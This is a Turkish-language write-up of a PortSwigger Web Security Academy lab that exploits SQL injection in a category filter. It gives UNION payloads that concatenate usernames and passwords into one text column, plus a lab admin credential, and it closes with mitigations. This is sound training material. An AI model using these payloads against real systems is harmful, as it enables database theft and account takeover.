# SQL Injection: UNION Attack ile Tek Kolonda Birden Fazla Değer Çekme

**Platform:** PortSwigger Web Security Academy | **Zorluk:** Practitioner

## Özet

Ürün kategorisi filtresindeki `category` parametresi üzerinden UNION attack ile, sorgunun yalnızca bir kolonu text kabul ettiği için `username` ve `password` değerleri string concatenation ile tek kolonda birleştirilerek `users` tablosundan çekildi ve `administrator` olarak giriş yapıldı.

## Zafiyet ve Tespit

Kategori filtresi isteği Burp Suite ile yakalandı (`GET /filter?category=Gifts`). Arka plandaki sorgunun şuna benzediği varsayıldı:

```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```

Önce kolon sayısı doğrulandı:

```
Gifts'+UNION+SELECT+NULL,NULL--
```

hatasız çalıştığı için 2 kolon olduğu belirlendi. Ardından hangi kolonun text kabul ettiği test edildi:

```
Gifts'+UNION+SELECT+NULL,'abc'--
```

hatasız çalışırken

```
Gifts'+UNION+SELECT+'abc',NULL--
```

hata verdi. Bu, yalnızca ikinci kolonun text veri kabul ettiğini gösterdi. Dolayısıyla `username` ve `password` değerleri ayrı kolonlara değil, tek bir text kolona yerleştirilmek zorundaydı.

## Payload

```
Gifts'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

- `||` operatörü ile `username` ve `password` değerleri tek bir string içinde birleştirildi.
- Araya konan `~` karakteri, response'ta kullanıcı adı ile parolayı birbirinden ayırt etmek için okunabilirlik amaçlı eklendi.
- Birinci kolon text kabul etmediği için `NULL` bırakıldı, birleştirilmiş değer yalnızca text kabul eden ikinci kolona yerleştirildi.

Response'ta `administrator~k3b0b8cc45gqe5c21r10` satırı görüntülendi ve bu bilgiyle login sayfasından `administrator` olarak giriş yapılarak lab tamamlandı.

## Etki ve Önlem

**Etki:** Sorgunun yalnızca tek bir text kolonu olması, veri sızdırmayı engellemez; string concatenation ile birden fazla sütun tek kolon üzerinden birleştirilip sızdırılabilir. Bu teknik, UNION attack'in kolon kısıtlamalarını aşmak için kullanılan temel yöntemlerden biridir.
**Önlem:** Parametreli sorgu kullanmak, ayrıca veritabanı hata mesajlarının ayrıntılı sorgu/sütun bilgisi içermeyecek şekilde yapılandırılması.
**Araçlar:** Burp Suite (Proxy, Repeater)
